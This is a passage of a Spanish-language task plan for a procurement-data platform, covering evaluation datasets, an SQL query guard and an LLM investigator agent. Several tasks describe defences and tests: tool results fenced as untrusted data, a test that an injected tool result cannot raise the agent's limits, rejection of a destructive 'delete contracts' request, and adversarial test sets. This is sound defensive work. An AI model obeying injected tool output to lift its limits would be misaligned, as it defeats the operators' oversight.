- **Fuera de alcance:** etiquetar (T-024); BM25 en el pool (entra por la regla de `judged@10` en T-026).
- **Riesgo → mitigación:** R-1 → la herramienta se termina y se prueba antes de empezar a etiquetar.

---
### T-024 · Etiquetar el conjunto `match`   tamaño:Manual (≤ 12 h)  riesgo:ALTO
- **Implementa:** FR-25 · SM-1
- **Depende de:** T-023
- **Leer primero:** eval/datasets/match/protocol.md
- **Tocar solo:** eval/datasets/match/qrels.jsonl, eval/datasets/match/protocol.md, eval/datasets/match/dataset.json
- **NO tocar:** eval/radar_eval/**, internal/**
- **Hecho cuando:**
  - [ ] Todos los pares del pool juzgados para los 60 perfiles, o para los que permita la regla de R-1 de evaluation-plan.md §1, con la reducción anotada en el protocolo.
  - [ ] 10 % de los juicios repetidos al menos 7 días después; kappa ponderado anotado en el protocolo.
  - [ ] Particiones 20/40 fijadas con semilla en `dataset.json`; horas empleadas anotadas.
- **Verificar:** `uv run --project eval python -m radar_eval.datasets check match --require-complete`
- **Fuera de alcance:** medir (T-025).
- **Riesgo → mitigación:** R-1 → seguimiento del avance a las 6 h; si va por debajo de la mitad, se reduce la partición de prueba.

---
### T-025 · Medir la línea base B0 de SM-1   tamaño:S  riesgo:MEDIO  TDD  *medición*
- **Implementa:** SM-1, SM-C3, FR-24
- **Depende de:** T-024
- **Leer primero:** docs/evaluation-plan.md §2, §3 y §6
- **Tocar solo:** eval/radar_eval/metrics.py, eval/radar_eval/run.py, eval/tests/test_metrics.py, eval/results/results.json, eval/results/runs.jsonl
- **NO tocar:** internal/**, eval/datasets/**
- **Interfaces:**
  - *Produce:* `radar_eval.metrics.ndcg_at_k(ranked: list[str], qrels: dict[str, int], k: int) -> float` · `recall_at_k`, `mrr_at_k`, `precision_at_k` con la misma firma · `radar_eval.metrics.bootstrap_ci(values: list[float], n: int = 10000, seed: int = 0) -> tuple[float, float]` · `python -m radar_eval.run --dataset <d> --split <s> --variants <lista> [--reason <texto>]`
- **Hecho cuando:**
  - [ ] Métricas probadas contra valores calculados a mano y con propiedades (nDCG ∈ [0,1]; orden ideal = 1).
  - [ ] `baseline` medida en desarrollo y en prueba (ejecución de prueba 1 registrada) antes que cualquier otra variante, con IC 95 %, costo y latencia.
- **Verificar:** `uv run --project eval pytest eval/tests/test_metrics.py -q && jq -e '[.rows[] | select(.dataset=="match" and .variant=="baseline")] | length == 2' eval/results/results.json`
- **Fuera de alcance:** otras variantes (T-026).
- **Riesgo → mitigación:** medir otra variante antes por descuido → `run.py` se niega a medir en `match` variantes distintas de `baseline` si no existe la fila de `baseline` de esa partición.

---
### T-026 · Medir las variantes de `match`, elegir configuración y publicar la tabla del ciclo 2   tamaño:L  riesgo:MEDIO  *medición*
- **Implementa:** FR-24, FR-8, SM-1, SM-5, SM-6 · **Decisión:** AD-1, ADR-0007; resuelve Q-5
- **Depende de:** T-025
- **Leer primero:** docs/evaluation-plan.md §4, §5 y §6 · docs/open-questions.md Q-5
- **Tocar solo:** internal/search/bm25.go, internal/search/variant.go, deploy/compose.yaml, eval/radar_eval/report.py, eval/radar_eval/ci_gate.py, eval/radar_eval/latency.py, eval/tests/test_report.py, eval/ablations.yaml, eval/prices.yaml, eval/results/results.json, eval/results/results.md, eval/results/reference-dev.json, eval/results/runs.jsonl, eval/results/failure-notes-match-dev.md, .github/workflows/ci.yml, README.md, docs/open-questions.md
- **NO tocar:** eval/datasets/**/qrels.jsonl (salvo ampliar el pool de desarrollo por la regla de `judged@10`), internal/match/**
- **Interfaces:**
  - *Produce:* `search.VariantBM25` (solo laboratorio) · `python -m radar_eval.ci_gate --reference <ruta> --max-drop <x> [--variants <lista>] [--smoke]` · `python -m radar_eval.report --out <ruta> [--readme README.md] [--check-cost] [--check-slo]` · `python -m radar_eval.latency --dataset <d> --variants <lista>`
- **Hecho cuando:**
  - [ ] Variante `bm25` en el perfil de compose `bm25` con `pg_search`, o la alternativa de Q-5; Q-5 cerrada.
  - [ ] Barrido de parámetros de evaluation-plan.md §4 en desarrollo; configuración elegida anotada en `results.md`.
  - [ ] Ejecución de prueba 2 con todas las variantes; tabla con IC, Δ frente a `baseline`, `judged@10`, costo mediano y p95.
  - [ ] `reference-dev.json` escrito; trabajo `eval-gate` en CI (variantes `baseline` y `fts`).
  - [ ] Recuento preliminar de causas de fallo en desarrollo en `failure-notes-match-dev.md` (alimenta el análisis del ciclo 2 que mencionan architecture.md §12 y data-sources.md §8).
  - [ ] Tabla del README actualizada con `report --readme`.
- **Verificar:** `uv run --project eval python -m radar_eval.ci_gate --reference eval/results/reference-dev.json --max-drop 0.02 && uv run --project eval python -m radar_eval.report --out eval/results/results.md --check-cost --check-slo`
- **Fuera de alcance:** análisis de fallos publicado (T-040).
- **Riesgo → mitigación:** R-6 (la combinada no supera a la línea base) → se publica igual con el recuento de fallos; el proyecto mide, no necesita ganar.

---

## M4 — Escala completa (ciclo 2, semana 6)

- [ ] T-027 Corpus completo, similares y latencia

---
### T-027 · Corpus completo: vectores, contratos similares, recall y latencia   tamaño:L  riesgo:ALTO  *medición*
- **Implementa:** FR-9, SM-2, SM-6; escenarios de calidad 2 y 4 · **Decisión:** ADR-0002, ADR-0003
- **Depende de:** T-026
- **Leer primero:** docs/architecture.md §2 (escenarios 2 y 4) y §6 · docs/adr/ADR-0002-postgresql-pgvector-como-unica-base.md
- **Tocar solo:** internal/search/similar.go, internal/search/similar_integration_test.go, internal/search/dense_integration_test.go, internal/httpapi/contracts.go, internal/httpapi/contracts_test.go, api/openapi.yaml, docs/measurements/T-027-escala.md, eval/results/results.json, eval/results/runs.jsonl
- **NO tocar:** internal/match/**, web/**
- **Interfaces:**
  - *Produce:* `(*search.Service).Similar(ctx context.Context, contractID string, limit int) ([]search.Hit, error)` · `GET /v1/contracts/{id}/similar`
- **Hecho cuando:**
  - [ ] Todos los textos únicos de contratos vectorizados en el laboratorio; duración de principio a fin (< 12 h objetivo) y tamaño del índice HNSW (≤ 2 GB objetivo) en `T-027-escala.md`.
  - [ ] `Similar` usa el vector del contrato, excluye la misma entidad (FR-9) y responde 404 para un identificador inexistente.
  - [ ] `TestDenseQueryPlanUsesIndex`: el plan de la rama semántica usa el índice HNSW.
  - [ ] Recall@10 del corpus completo en la partición de prueba de `recall` registrado (ejecución de prueba 2 del conjunto).
  - [ ] p95 de búsqueda de contratos y de similares desde el cliente y tiempo dentro de la base, registrados.
- **Verificar:** `go test -tags integration -count=1 ./internal/search/ -run 'TestSimilar|TestDenseQueryPlanUsesIndex' && uv run --project eval python -m radar_eval.recall --dataset recall --split test --corpus full --record && grep -q 'p95' docs/measurements/T-027-escala.md`
- **Fuera de alcance:** interfaz de similares (T-039).
- **Riesgo → mitigación:** el escenario 4 no se cumple → se ajusta `ef_search` y candidatos en desarrollo; si sigue sin cumplirse, se activa la revisión de ADR-0002.

---

## M5 — Grafo, señales y consulta estructurada (ciclo 3)

- [ ] T-028 Ofertas, proveedores y representantes
- [ ] T-029 Grafo, ficha y red
- [ ] T-030 Señales
- [ ] T-031 Esquema `qa` y guarda
- [ ] T-032 Cliente de modelo y consulta estructurada
- [ ] T-033 Conjunto `sql`
- [ ] T-034 Medir la consulta estructurada
- [ ] T-039 (adelantada desde M7) Interfaz de ficha, red y señales

---
### T-028 · Ingesta de ofertas, proveedores registrados y representantes legales   tamaño:L  riesgo:ALTO
- **Implementa:** FR-1, FR-2, FR-3 · **Decisión:** ADR-0004
- **Depende de:** T-014, T-019
- **Leer primero:** docs/data-sources.md §4 (`hgi6-6wh3`, `qmzu-gj57`) · docs/adr/ADR-0004-privacidad-por-construccion.md
- **Tocar solo:** migrations/0009_bids.sql, internal/ingest/bids.go, internal/ingest/suppliers.go, internal/ingest/bids_suppliers_test.go, internal/ingest/suppression.go, internal/catalog/bid.go, internal/catalog/supplier.go, internal/ingest/testdata/sentinel_bids_page.json, .github/workflows/ingest-demo.yml
- **NO tocar:** internal/graph/**, internal/httpapi/**
- **Interfaces:**
  - *Produce:* `catalog.Bid{TenderID, SupplierID string; PublishedAt time.Time}` · `(*catalog.Store).UpsertBids(ctx context.Context, bs []catalog.Bid) (catalog.UpsertStats, error)` · `ingest.SuppressLegalRep`
- **Hecho cuando:**
  - [ ] `radar ingest --dataset bids` y `--dataset suppliers` con sus listas permitidas, transformados e idempotentes; `is_sme`, departamento y categoría del registro en `supplier`.
  - [ ] Representantes del registro de proveedores solo para personas jurídicas, con `RepID`; relleno descartado.
  - [ ] La lista de supresión acepta `legal_rep` y la ingesta la aplica.
  - [ ] `TestSentinel` extendido a las páginas de ofertas y de proveedores; `TestPrivacyInvariants` en verde.
  - [ ] `ingest-demo.yml` ingiere ofertas y proveedores de la porción.
- **Verificar:** `go test -count=1 ./internal/ingest/... && go test -tags integration -count=1 ./internal/ingest/... ./internal/catalog/...`
- **Fuera de alcance:** valores ofertados (`wi7w-2nvm`, diferido).
- **Riesgo → mitigación:** el mismo representante con dos formatos de documento → `NormalizeDoc` antes del HMAC; prueba con ambos formatos.

---
### T-029 · Grafo de aristas, ficha de proveedor y red a dos saltos   tamaño:L  riesgo:MEDIO
- **Implementa:** FR-14, FR-15 · **Decisión:** ADR-0006
- **Depende de:** T-028
- **Leer primero:** docs/adr/ADR-0006-grafo-estructurado-y-agente-propio.md · docs/security-baseline.md TH-11, AB-5
- **Tocar solo:** migrations/0010_graph.sql, internal/graph/build.go, internal/graph/neighbors.go, internal/graph/graph_integration_test.go, internal/httpapi/suppliers.go, internal/httpapi/suppliers_test.go, api/openapi.yaml, cmd/radar/main.go
- **NO tocar:** internal/search/**, internal/sqlqa/**
- **Interfaces:**
  - *Produce:* `graph.NewStore(pool *pgxpool.Pool, clock platform.Clock) *graph.Store` · `(*Store).Build(ctx context.Context) (graph.BuildReport, error)` · `(*Store).Neighbors(ctx context.Context, supplierID string, hops int) (graph.Network, error)` · `graph.Network{Nodes []graph.Node; Edges []graph.Edge; Truncated bool}` · `graph.Node{Kind, ID, Label string}` · `graph.Edge{Type, Src, Dst string; Weight int; Evidence []string}` · `(*catalog.Store).SupplierProfile(ctx context.Context, id string) (catalog.SupplierProfile, error)` · `GET /v1/suppliers/{id}`, `GET /v1/suppliers/{id}/network?hops=`
- **Hecho cuando:**
  - [ ] `0010` crea `edge` y `signal`; `radar graph` construye `represented_by`, `bid_on` y `co_bidder` según ADR-0006.
  - [ ] Ficha de persona jurídica: contratos paginados, entidades, valor total y representantes por nombre (FR-14).
  - [ ] Red hasta `hops ≤ 2` y 50 vecinos por salto con `truncated`; `hops=3` → 400; cada arista con sus registros enlazados (FR-15).
  - [ ] `TestNaturalPersonIs404` (AB-5); `TestNeighborsTwoHopsBounded`.
  - [ ] p95 de `Neighbors` en el laboratorio anotado en el PR.
- **Verificar:** `go test -tags integration -count=1 ./internal/graph/... && go test -count=1 ./internal/httpapi/ -run 'TestSupplier|TestNetwork|TestNaturalPersonIs404'`
- **Fuera de alcance:** señales (T-030); interfaz (T-039).
- **Riesgo → mitigación:** proveedores con miles de co-oferentes → límite por salto y orden por peso.

*Punto de control: US-5 funciona por la API (con T-030).*

---
### T-030 · Señales por entidad y proveedor   tamaño:M  riesgo:MEDIO
- **Implementa:** FR-16 · SM-C5 · **Decisión:** ADR-0006
- **Depende de:** T-029
- **Leer primero:** docs/adr/ADR-0006-grafo-estructurado-y-agente-propio.md (señales) · docs/data-sources.md §2 (modalidades competitivas)
- **Tocar solo:** internal/graph/signals.go, internal/graph/signals_test.go, internal/graph/signals_integration_test.go, internal/httpapi/buyers.go, internal/httpapi/buyers_test.go, api/openapi.yaml
- **NO tocar:** internal/agent/**, web/**
- **Interfaces:**
  - *Produce:* `graph.Signal{Type, Definition string; SubjectKind, SubjectID string; Value float64; Evidence []string; ComputedAt time.Time}` · `(*Store).ComputeSignals(ctx context.Context) (int, error)` · `(*Store).Signals(ctx context.Context, subjectKind, subjectID string) ([]graph.Signal, error)` · `GET /v1/buyers/{id}/signals`
- **Hecho cuando:**
  - [ ] `single_bidder_v1`, `buyer_concentration_v1` y `shared_rep_bidders_v1` con las definiciones de ADR-0006; `radar graph` las calcula tras construir aristas.
  - [ ] Cada señal muestra definición, valor y registros; una señal sin registros no se devuelve.
  - [ ] `TestSignalTextIsNeutral`: ningún texto contiene términos de la lista de calificativos (AB-6).
- **Verificar:** `go test -count=1 ./internal/graph/ -run TestSignalTextIsNeutral && go test -tags integration -count=1 ./internal/graph/ -run TestSignals`
- **Fuera de alcance:** puntaje de riesgo agregado (no-objetivo del PRD).
- **Riesgo → mitigación:** leer una señal como acusación (R-4) → redacción fija de la definición y enlace a evidencia obligatorio.

---
### T-031 · Esquema `qa`, rol `radar_ro` y guarda de consultas   tamaño:L  riesgo:ALTO  TDD
- **Implementa:** FR-18 · **Decisión:** ADR-0005, AD-6
- **Depende de:** T-028
- **Leer primero:** docs/adr/ADR-0005-consulta-estructurada-sobre-vistas.md · docs/security-baseline.md TH-16 a TH-18, AB-7 a AB-9
- **Tocar solo:** migrations/0011_qa.sql, deploy/initdb/01-roles.sh, deploy/compose.yaml, internal/sqlqa/guard.go, internal/sqlqa/guard_test.go, internal/sqlqa/cost.go, internal/sqlqa/views_integration_test.go, internal/platform/config.go, .env.example, go.mod, go.sum, docs/adr/ADR-0005-consulta-estructurada-sobre-vistas.md
- **NO tocar:** internal/llm/**, internal/httpapi/**
- **Interfaces:**
  - *Produce:* `sqlqa.NewGuard(allowedFuncs []string) *sqlqa.Guard` · `sqlqa.DefaultAllowedFuncs []string` · `(*Guard).Check(sql string) (sqlqa.Plan, error)` · `sqlqa.Plan{SQL string; Relations []string}` · `sqlqa.Rejection{Reason string}` (implementa `error`; `errors.Is(err, sqlqa.ErrRejected)`) · `sqlqa.CheckCost(ctx context.Context, conn *pgxpool.Pool, sql string, maxCost float64) error` · `RADAR_RO_DATABASE_URL`, `RADAR_SQL_MAX_COST`
- **Hecho cuando:**
  - [ ] `0011` crea el esquema `qa`, las seis vistas de ADR-0005 con comentarios de columna en español y el rol `radar_ro` `NOLOGIN` con `USAGE` y `SELECT` solo sobre `qa`; `deploy/initdb/01-roles.sh` crea el usuario de conexión `radar_qa` miembro de `radar_ro` en compose (en Neon se crea igual desde la consola, anotado en el PR).
  - [ ] `TestGuard`: tabla de casos de AB-7, AB-8 y AB-9 rechazados con motivo, y 20 consultas válidas aceptadas; propiedad: toda consulta aceptada, envuelta, es un único `SELECT` sobre `qa`.
  - [ ] `TestReadOnlyRole`: `INSERT`, `UPDATE`, `DELETE`, `CREATE`, `COPY` y lecturas de `public.*` con `radar_ro` fallan por permisos.
  - [ ] `TestQaViewsHaveNoPersonalColumns`: ninguna vista tiene columnas de nombre de persona ni de la lista prohibida.
  - [ ] `RADAR_SQL_MAX_COST` calibrado con las 20 consultas válidas y anotado en ADR-0005.
- **Verificar:** `go test -count=1 ./internal/sqlqa/ -run TestGuard && go test -tags integration -count=1 ./internal/sqlqa/ -run 'TestReadOnlyRole|TestQaViewsHaveNoPersonalColumns'`
- **Fuera de alcance:** generación con modelo (T-032).
- **Riesgo → mitigación:** cgo rompe la compilación en Windows → la compilación oficial es la del contenedor y la de CI; en local basta con MinGW.

---
### T-032 · Cliente de modelo de lenguaje y servicio de consulta estructurada   tamaño:L  riesgo:ALTO
- **Implementa:** FR-17, FR-18, FR-21 · **Decisión:** ADR-0005, AD-4
- **Depende de:** T-031, T-017
- **Leer primero:** docs/architecture.md §8 (por qué esto no es un agente) y §10 · docs/security-baseline.md TH-06, TH-31, TH-37
- **Tocar solo:** internal/llm/client.go, internal/llm/workersai.go, internal/llm/fake.go, internal/llm/client_test.go, internal/sqlqa/service.go, internal/sqlqa/service_test.go, internal/httpapi/sqlqueries.go, internal/httpapi/sqlqueries_test.go, migrations/0012_sql_query_log.sql, api/openapi.yaml, internal/platform/config.go, internal/platform/config_test.go, .env.example
- **NO tocar:** internal/agent/**, internal/toolset/**
- **Interfaces:**
  - *Produce:* `llm.Message{Role, Content, ToolCallID string}` · `llm.ToolSpec{Name, Description string; InputSchema json.RawMessage}` · `llm.ToolCall{ID, Name string; Arguments json.RawMessage}` · `llm.Usage{InputTokens, OutputTokens int; CostUSD float64}` · `llm.Request{System string; Messages []llm.Message; Tools []llm.ToolSpec; MaxOutputTokens int; ResponseSchema json.RawMessage}` · `llm.Response{Text string; ToolCalls []llm.ToolCall; Usage llm.Usage}` · `llm.Client` interfaz `{ Complete(ctx context.Context, r llm.Request) (llm.Response, error); Model() string }` · `llm.Prices{InputPerMTok, OutputPerMTok float64}` · `llm.NewWorkersAI(accountID, apiToken, model string, p llm.Prices, hc *http.Client) llm.Client` · `llm.WithBreaker(c llm.Client, failures int, cooldown time.Duration, clock platform.Clock) llm.Client` · `llm.NewFake(script []llm.Response) *llm.Fake` · `llm.ErrUnavailable` · `sqlqa.Variant` con `VariantZeroShot`, `VariantFewShot`, `VariantFewShotRetry` · `sqlqa.Answer{SQL string; Columns []string; Rows [][]any; RowCount int; Truncated bool; Answerable bool; DataUpdatedAt time.Time; Usage llm.Usage}` · `sqlqa.NewService(ro *pgxpool.Pool, app *pgxpool.Pool, c llm.Client, g *budget.Gate, guard *sqlqa.Guard, maxCost float64, clock platform.Clock) *sqlqa.Service` · `(*Service).Answer(ctx context.Context, question string, v sqlqa.Variant) (sqlqa.Answer, error)` · `POST /v1/sql-queries {question, variant?}`
- **Hecho cuando:**
  - [ ] Cortacircuitos: tras 5 fallos seguidos, 60 s sin llamar y `llm.ErrUnavailable`; estado en `circuit_breaker_open`.
  - [ ] Dada una pregunta de agregación, la respuesta trae consulta, columnas, filas, número de filas, `truncated` y fecha de los datos (FR-17); más de 200 filas → 200 y `truncated: true`.
  - [ ] Dada una pregunta sin respuesta en las vistas, `answerable: false` con mensaje.
  - [ ] Dada "borra los contratos de 2020", 422 `QUERY_REJECTED` y nada se ejecuta (FR-18, AB-7); el rechazo queda en `sql_query_log`.
  - [ ] Con el tope agotado, 429 `BUDGET_EXHAUSTED`; con el proveedor caído, 503 `UPSTREAM_UNAVAILABLE`.
  - [ ] `TestNoSecretsInLogs`; `TestDemoRejectsUnpaidGemini` (`RADAR_DEPLOYMENT=demo` con `RADAR_LLM_PROVIDER=gemini` exige `RADAR_LLM_PAID_TIER=true`).
  - [ ] `Idempotency-Key` aplicado; `radar purge` borra `sql_query_log` de más de 90 días.
  - [ ] `.env.example` añade `RADAR_LLM_PROVIDER=none`, `RADAR_LLM_MODEL=`, `RADAR_LLM_PAID_TIER=false`.
- **Verificar:** `go test -count=1 ./internal/llm/... && go test -count=1 ./internal/sqlqa/... && go test -count=1 ./internal/httpapi/ -run TestSQLQueries && go test -count=1 ./internal/platform/ -run TestDemoRejectsUnpaidGemini`
- **Fuera de alcance:** adaptador de Gemini y comparación de modelos (T-034); interfaz (T-041).
- **Riesgo → mitigación:** respuestas del modelo con formato inválido → `ResponseSchema` y un reintento; el segundo fallo devuelve `answerable: false`.

*Punto de control: US-6 funciona por la API.*

---
### T-033 · Conjunto etiquetado `sql`   tamaño:Manual (≤ 12 h)  riesgo:ALTO
- **Implementa:** FR-25 · SM-3 · **Decisión:** ADR-0005, ADR-0007
- **Depende de:** T-032
- **Leer primero:** docs/evaluation-plan.md §1.3 · docs/adr/ADR-0005-consulta-estructurada-sobre-vistas.md
- **Tocar solo:** eval/datasets/sql/protocol.md, eval/datasets/sql/dataset.json, eval/datasets/sql/questions.jsonl, eval/datasets/sql/gold.jsonl, eval/datasets/sql/adversarial.jsonl, internal/sqlqa/gold.go, cmd/radar/main.go, eval/snapshots.lock
- **NO tocar:** internal/sqlqa/guard.go, internal/sqlqa/service.go
- **Interfaces:**
  - *Produce:* `radar sqlqa gold --in eval/datasets/sql/questions.jsonl --out eval/datasets/sql/gold.jsonl`
- **Hecho cuando:**
  - [ ] Instantánea `public-slice` redactada creada, publicada y registrada; `dataset.json` la declara.
  - [ ] 120 preguntas con las cuotas del plan, consulta de referencia, `ordered` y `answerable`; 30 peticiones adversariales.
  - [ ] `radar sqlqa gold` ejecuta las referencias con la misma guarda y el rol `radar_ro`; toda referencia pasa la guarda (o se anota como rechazo indebido para T-034).
  - [ ] Particiones 40/80 con semilla; horas anotadas.
- **Verificar:** `uv run --project eval python -m radar_eval.datasets check sql --require-complete`
- **Fuera de alcance:** medir (T-034).
- **Riesgo → mitigación:** R-1 → mínimo de 60 preguntas de prueba si el avance a las 6 h va por debajo de la mitad.

---
### T-034 · Medir la consulta estructurada y elegir el modelo de lenguaje   tamaño:L  riesgo:MEDIO  *medición*
- **Implementa:** SM-3, SM-5, SM-6; mide A-13 · **Decisión:** ADR-0005; resuelve Q-4
- **Depende de:** T-033
- **Leer primero:** docs/evaluation-plan.md §1.3, §4 y §6 · docs/architecture.md §9 (modelo de lenguaje) · docs/security-baseline.md TH-06
- **Tocar solo:** internal/llm/gemini.go, internal/llm/gemini_test.go, internal/sqlqa/prompts.go, internal/sqlqa/prompts_test.go, eval/radar_eval/sqlacc.py, eval/tests/test_sqlacc.py, eval/prices.yaml, eval/results/results.json, eval/results/results.md, eval/results/model-choice.md, eval/results/runs.jsonl, docs/open-questions.md
- **NO tocar:** internal/sqlqa/guard.go, eval/datasets/sql/**
- **Interfaces:**
  - *Produce:* `llm.NewGemini(apiKey, model string, p llm.Prices, hc *http.Client) llm.Client` · `radar_eval.sqlacc.execution_match(pred: Result, gold: Result, ordered: bool) -> bool`
- **Hecho cuando:**
  - [ ] `execution_match` probado (orden, columnas permutadas, redondeo, sin respuesta).
  - [ ] `zero_shot` medida en desarrollo y prueba (ejecución 1) antes que las demás.
  - [ ] `few_shot` y `few_shot_retry` con los tres modelos candidatos en desarrollo; elección por costo contra calidad en `model-choice.md`; Q-4 cerrada con el proveedor de la instancia pública.
  - [ ] Ejecución de prueba 2 con la configuración elegida; 100 % de rechazo adversarial; costo y latencia.
- **Verificar:** `uv run --project eval pytest eval/tests/test_sqlacc.py -q && jq -e '[.rows[] | select(.dataset=="sql" and .split=="test")] | length >= 2' eval/results/results.json`
- **Fuera de alcance:** interfaz (T-041).
- **Riesgo → mitigación:** A-13 falla (ningún candidato > 60 % en desarrollo) → se publica y se revisa ADR-0005 (señal de revisión).

---

## M6 — Agente y servidor de herramientas (ciclo 4, semanas 1-3)

- [ ] T-035 Herramientas y bucle del agente
- [ ] T-036 Conjunto `investigation`
- [ ] T-037 Medir el agente
- [ ] T-038 Servidor MCP

---
### T-035 · Herramientas compartidas y bucle del agente investigador   tamaño:L  riesgo:ALTO  TDD
- **Implementa:** FR-19, FR-20, FR-21 · **Decisión:** ADR-0006, AD-5
- **Depende de:** T-030, T-034
- **Leer primero:** docs/adr/ADR-0006-grafo-estructurado-y-agente-propio.md · docs/architecture.md §8 (investigación) · docs/security-baseline.md TH-19 a TH-22, AB-11, §8
- **Tocar solo:** internal/toolset/tools.go, internal/toolset/tools_test.go, internal/agent/runner.go, internal/agent/citations.go, internal/agent/language.go, internal/agent/runner_test.go, internal/agent/language_test.go, internal/httpapi/investigations.go, internal/httpapi/investigations_test.go, migrations/0013_investigation.sql, api/openapi.yaml, internal/platform/config.go, .env.example
- **NO tocar:** internal/search/**, internal/graph/**, internal/sqlqa/** (solo se consumen)
- **Interfaces:**
  - *Consume:* `search.Service.Search`, `graph.Store.Neighbors`, `graph.Store.Signals`, `sqlqa.Service.Answer`, `catalog.Store.SupplierProfile`, `llm.Client`, `budget.Gate`
  - *Produce:* `toolset.Result{Content string; RecordIDs []string; Truncated bool}` · `toolset.Tool{Name, Description string; InputSchema json.RawMessage; Handler func(ctx context.Context, args json.RawMessage) (toolset.Result, error)}` · `toolset.Deps{Search *search.Service; Graph *graph.Store; SQL *sqlqa.Service; Catalog *catalog.Store}` · `toolset.Tools(d toolset.Deps) []toolset.Tool` con `search_tenders`, `search_contracts`, `get_supplier`, `get_supplier_network`, `get_buyer_signals`, `run_structured_query` · `agent.Mode` con `ModeLoop`, `ModeSingleStep`, `ModeLoopNoGraph`, `ModeLoopNoSQL` · `agent.Limits{MaxSteps int; MaxCostUSD float64; Timeout time.Duration}` · `agent.Claim{Text string; Citations []string}` · `agent.Answer{Claims []agent.Claim; Abstained bool; Unverified bool; FlaggedLanguage []string}` · `agent.Step{Tool string; Args json.RawMessage; Summary string; RecordIDs []string; Usage llm.Usage; Duration time.Duration}` · `agent.Investigation{ID uuid.UUID; Question string; Answer agent.Answer; Steps []agent.Step; CostUSD float64; Duration time.Duration; LimitReached string}` · `agent.NewRunner(c llm.Client, g *budget.Gate, tools []toolset.Tool, pool *pgxpool.Pool, clock platform.Clock) *agent.Runner` · `(*Runner).Run(ctx context.Context, question string, m agent.Mode, l agent.Limits) (agent.Investigation, error)` · `agent.ValidateCitations(a agent.Answer, steps []agent.Step) error` · `agent.FlagAccusatory(text string) []string` · `POST /v1/investigations`, `GET /v1/investigations/{id}`
- **Hecho cuando:**
  - [ ] Cada herramienta valida argumentos contra su esquema, devuelve ≤ 20 elementos y ≤ 4.000 caracteres, y nunca nombres de representantes (`TestNoRepNamesInResults`); todas son de solo lectura (`TestAllToolsReadOnly`).
  - [ ] Los resultados se pasan al modelo dentro de un bloque JSON marcado como dato no confiable.
  - [ ] `TestInjectedToolResultCannotRaiseLimits` (AB-11): termina en ≤ 8 pasos y ≤ `RADAR_INVESTIGATION_MAX_USD`.
  - [ ] Al alcanzar el máximo de pasos o de costo, termina con lo hallado y `limit_reached` (FR-21).
  - [ ] `ValidateCitations` exige al menos una cita por afirmación y que toda cita esté en `RecordIDs` de algún paso; un fallo pide una corrección y el segundo marca `unverified`.
  - [ ] `FlagAccusatory` detecta la lista de calificativos y la respuesta lleva el aviso (TH-22).
  - [ ] La traza guarda herramienta, argumentos, resumen, tokens, costo y duración (FR-20); `GET` la devuelve con nombres de representantes sustituidos en el servidor desde `rep:<token>`.
  - [ ] `Idempotency-Key`, semáforo de 2 investigaciones simultáneas, purga a 90 días; `.env.example` añade `RADAR_INVESTIGATION_MAX_USD=0.02`.
- **Verificar:** `go test -count=1 ./internal/toolset/... && go test -count=1 ./internal/agent/... && go test -count=1 ./internal/httpapi/ -run TestInvestigations`
- **Fuera de alcance:** interfaz (T-041); servidor MCP (T-038).
- **Riesgo → mitigación:** el modelo ignora el formato de respuesta → `ResponseSchema` y la misma corrección única.

*Punto de control: US-7 funciona por la API.*

---
### T-036 · Conjunto etiquetado `investigation`   tamaño:Manual (≤ 12 h)  riesgo:ALTO
- **Implementa:** FR-25 · SM-4, SM-C1
- **Depende de:** T-035
- **Leer primero:** docs/evaluation-plan.md §1.4 · docs/security-baseline.md AB-11, AB-12
- **Tocar solo:** eval/datasets/investigation/protocol.md, eval/datasets/investigation/dataset.json, eval/datasets/investigation/tasks.jsonl, eval/datasets/investigation/adversarial.jsonl, testdata/eval/adversarial_records.ndjson.gz
- **NO tocar:** internal/**, eval/radar_eval/**
- **Hecho cuando:**
  - [ ] 50 tareas con tipo de respuesta, respuesta de referencia, procedimiento, evidencia, `answerable` (8 sin respuesta) y herramientas mínimas; partición 20/30.
  - [ ] 15 tareas adversariales sobre registros sintéticos marcados, que solo se cargan en la instantánea de evaluación.
  - [ ] Horas anotadas.
- **Verificar:** `uv run --project eval python -m radar_eval.datasets check investigation --require-complete`
- **Fuera de alcance:** medir (T-037).
- **Riesgo → mitigación:** respuestas de referencia que dependen de la fecha → todas se calculan contra la instantánea `public-slice`.

---
### T-037 · Medir el agente contra la línea base de un paso   tamaño:L  riesgo:MEDIO  *medición*
- **Implementa:** SM-4, SM-C1, SM-5, SM-6; mide A-13 · **Decisión:** ADR-0006
- **Depende de:** T-036
- **Leer primero:** docs/evaluation-plan.md §1.4, §3 y §6
- **Tocar solo:** eval/radar_eval/agentscore.py, eval/tests/test_agentscore.py, eval/results/results.json, eval/results/results.md, eval/results/citation-audit.md, eval/results/runs.jsonl, eval/results/model-choice.md
- **NO tocar:** internal/**, eval/datasets/**
- **Interfaces:**
  - *Produce:* `radar_eval.agentscore.score(task: Task, inv: Investigation) -> Outcome`
- **Hecho cuando:**
  - [ ] `score` probado por tipo de respuesta, abstención y citas.
  - [ ] `single_step` medida en desarrollo y prueba (ejecución 1) antes que `loop`.
  - [ ] `loop`, `loop_no_graph` y `loop_no_sql` en desarrollo; `loop` en prueba (ejecución 2); partición `adversarial` reportada.
  - [ ] Auditoría manual del soporte de citas de la prueba en `citation-audit.md`; SM-C1 calculada.
- **Verificar:** `uv run --project eval pytest eval/tests/test_agentscore.py -q && jq -e '[.rows[] | select(.dataset=="investigation" and .split=="test")] | length >= 2' eval/results/results.json`
- **Fuera de alcance:** análisis de fallos (T-040).
- **Riesgo → mitigación:** costo por encima de SM-5 → se reporta junto con la variante más barata que cumpla el tope (SM-C4).

---
### T-038 · Servidor MCP de solo lectura   tamaño:M  riesgo:MEDIO
- **Implementa:** FR-23 · US-8 · **Decisión:** AD-5; confirma A-12 (SDK); resuelve Q-6
- **Depende de:** T-035
- **Leer primero:** docs/architecture.md §7 (`POST /mcp`) y §9 (servidor de herramientas) · docs/security-baseline.md TH-03, TH-24
- **Tocar solo:** internal/mcpserver/server.go, internal/mcpserver/server_test.go, internal/mcpserver/server_integration_test.go, migrations/0014_api_key.sql, internal/httpapi/server.go, cmd/radar/main.go, go.mod, go.sum, docs/adr/ADR-0001-monolito-modular-en-go.md, docs/open-questions.md
- **NO tocar:** internal/toolset/** (solo se consume)
- **Interfaces:**
  - *Produce:* `mcpserver.New(tools []toolset.Tool, pool *pgxpool.Pool, gate *budget.Gate) http.Handler` · subcomandos `radar apikey create --label <x>`, `radar apikey revoke --id <x>`, `radar mcp` (transporte stdio para uso local)
- **Hecho cuando:**
  - [ ] SDK oficial de MCP para Go con versión exacta y línea en ADR-0001; revisión del protocolo soportada anotada (A-12).
